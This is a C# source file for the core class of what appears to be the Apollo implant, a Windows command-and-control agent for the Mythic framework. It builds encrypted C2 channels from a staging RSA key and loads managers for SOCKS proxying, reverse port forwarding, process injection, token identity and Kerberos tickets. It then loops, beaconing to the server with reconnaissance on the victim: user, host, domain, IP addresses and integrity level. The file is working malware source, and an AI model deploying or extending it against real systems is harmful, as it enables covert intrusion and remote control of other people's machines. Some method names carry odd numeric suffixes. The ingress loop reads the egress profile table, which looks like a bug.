using System;
using System.Linq;
using ApolloInterop.Interfaces;
using ApolloInterop.Structs.MythicStructs;
using AM = Apollo.Management;
using System.Net;
using System.Net.Sockets;
using Microsoft.Win32;
using System.Net.NetworkInformation;
using System.Collections.Generic;
using System.IO;

namespace Apollo.Agent
{
    public class Apollo : ApolloInterop.Classes.Agent
    {

        public Apollo(string uuid) : base(uuid)
        {
            Api = new Api.Api();
            C2ProfileManager = new AM.C2.C2ProfileManager(this);
            PeerManager = new AM.Peer.PeerManager(this);
            SocksManager = new AM.Socks.SocksManager(this);
            RpfwdManager = new AM.Rpfwd.RpfwdManager(this);
            TaskManager = new AM.Tasks.TaskManager(this);
            FileManager = new AM.Files.FileManager(this);
            IdentityManager = new AM.Identity.IdentityManager(this);
            ProcessManager = new Process.ProcessManager(this);
            InjectionManager = new Injection.InjectionManager(this);
            TicketManager = new KerberosTickets.KerberosTicketManager(this);
            

            foreach (string egressProfileName in Config.EgressProfiles.Keys)
            {
                var profileMap = Config.EgressProfiles[egressProfileName];

                var cryptography = CreateType4(profileMap.TCryptography, new object[] { Config.PayloadUUID, Config.StagingRSAPrivateKey });
                var serializerInstance = CreateType4(profileMap.TSerializer, new object[] { cryptography });
                var c2ProfileInstance = CreateType4(profileMap.TC2Profile, new object[]
                {
                    profileMap.Parameters,
                    (ISerializer)serializerInstance,
                    this
                });

                C2ProfileManager.AddEgress((IC2Profile)c2ProfileInstance);
            }

            if (C2ProfileManager.GetEgressCollection().Length == 0)
            {
                throw new Exception("No egress profiles specified.");
            }

            foreach (string ingressProfileName in Config.IngressProfiles.Keys)
            {
                var profileMap = Config.EgressProfiles[ingressProfileName];

                var cryptography = CreateType4(profileMap.TCryptography, new object[] { Config.PayloadUUID, Config.StagingRSAPrivateKey });
                var serializerInstance = CreateType4(profileMap.TSerializer, new object[] { cryptography });
                var c2ProfileInstance = CreateType4(profileMap.TC2Profile, new object[]
                {
                    profileMap.Parameters,
                    (ISerializer)serializerInstance,
                    this
                });

                C2ProfileManager.AddIngress((IC2Profile)c2ProfileInstance);
            }
        }

        public override void Start()
        {
            while (Alive)
            {
                if (Checkin3())
                {
                    IC2Profile[] connectedEgressProfiles = C2ProfileManager.GetConnectedEgressCollection();
                    foreach(var egressProfile in connectedEgressProfiles)
                    {
                        egressProfile.Start();
                    }
                }
                System.Threading.Thread.Sleep(1000);
            }
        }

        private static string[] GetIPs1()
        {
            var networkInterfaces = NetworkInterface.GetAllNetworkInterfaces()
                .Where(networkInterface =>
                    networkInterface.OperationalStatus == OperationalStatus.Up && networkInterface.NetworkInterfaceType != NetworkInterfaceType.Loopback
                )
                .OrderBy(networkInterface => networkInterface.GetIPProperties().GatewayAddresses.Count); // Push interfaces with a gateway to the front

            var ipAddresses = new List<string>();
            foreach (var networkInterface in networkInterfaces)
            {
                var unicastAddresses = networkInterface.GetIPProperties().UnicastAddresses;

                // Put the IPv4 addresses before the IPv6 addresses
                ipAddresses.AddRange(
                    unicastAddresses.Where(unicastAddress => unicastAddress.Address.AddressFamily == AddressFamily.InterNetwork)
                    .Select(unicastAddress => unicastAddress.Address.ToString())
                );

                ipAddresses.AddRange(
                    unicastAddresses.Where(unicastAddress => unicastAddress.Address.AddressFamily == AddressFamily.InterNetworkV6)
                    .Select(unicastAddress => unicastAddress.Address.ToString())
                );
            }

            return [.. ipAddresses];
        }

        private static string GetOSVersion2()
        {
            return Registry.GetValue(@"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion", "ProductName", "").ToString() + " " + Registry.GetValue(@"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion", "ReleaseId", "");
        }

        private bool Checkin3()
        {
            CheckinMessage checkinMessage = new CheckinMessage()
            {
                Action = "checkin",
                OS = $"{GetOSVersion2()} {Environment.OSVersion.Version}",
                User = Environment.UserName,
                Host = Dns.GetHostName(),
                PID = System.Diagnostics.Process.GetCurrentProcess().Id,
                ProcessName = System.Diagnostics.Process.GetCurrentProcess().ProcessName,
                IPs = GetIPs1(),
                UUID = UUID,
                Architecture = IntPtr.Size == 8 ? "x64" : "x86",
                Domain = Environment.UserDomainName,
                // Modify this later.
                IntegrityLevel = IdentityManager.GetIntegrityLevel(),
                ExternalIP = "",
                Cwd= Directory.GetCurrentDirectory(),
            };
            bool connected = false;
            foreach(var egressProfile in C2ProfileManager.GetEgressCollection())
            {
                try
                {
                    if (egressProfile.Connect(checkinMessage, delegate (MessageResponse response)
                    {
                        UUID = response.ID;
                        connected = true;
                        return true;
                    }))
                    {
                        break;
                    }
                } catch
                {
                    
                }
            }
            return connected;

        }

        private object CreateType4(Type targetType, object[] constructorArgs)
        {
            return Activator.CreateInstance(targetType, constructorArgs);
        }

        public override void Exit()
        {
            base.Exit();
        }
    }
}
